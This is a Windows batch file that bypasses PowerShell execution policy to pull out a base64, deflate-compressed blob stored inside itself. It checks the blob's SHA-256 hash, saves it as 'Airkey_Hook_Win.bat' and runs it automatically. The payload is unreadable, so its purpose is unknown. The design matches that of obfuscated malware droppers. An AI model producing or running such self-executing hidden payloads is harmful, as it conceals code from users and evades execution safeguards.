@echo off
setlocal
set "F=%~f0"
set "O=%~dp0Airkey_Hook_Win.bat"
set "H=1dba8c5efb5aeec11d4116a4c92d9b85f154b5972adb1be0678f154f9b9f644b"
set "P=$ErrorActionPreference='Stop';try{"
set "P=%P%$t=Get-Content -LiteralPath $env:F -Raw;"
set "P=%P%$b=($t -split ('---AK'+'B64---'),2)[1] -replace '\s','';"
set "P=%P%$ms=New-Object IO.MemoryStream(,[Convert]::FromBase64String($b));"
set "P=%P%$cm=[IO.Compression.CompressionMode]0;$ds=New-Object IO.Compression.DeflateStream($ms,$cm);"
set "P=%P%$os=New-Object IO.MemoryStream;$ds.CopyTo($os);$r=$os.ToArray();"
set "P=%P%$s=[BitConverter]::ToString([Security.Cryptography.SHA256]::Create().ComputeHash($r));"
set "P=%P%if(($s -replace '-','').ToLower() -ne $env:H){throw 'SHA mismatch'};"
set "P=%P%[IO.File]::WriteAllBytes($env:O,$r);Write-Host ('[OK] '+$env:O);"
set "P=%P%}catch{Write-Host ('[FAIL] '+$_.Exception.Message);exit 1}"
powershell -NoP -Ep Bypass -C "%P%"
if errorlevel 1 (pause & exit /b 1)
if /i "%~1"=="--extract-only" exit /b 0
call "%O%"
exit /b 0
---AKB64---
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
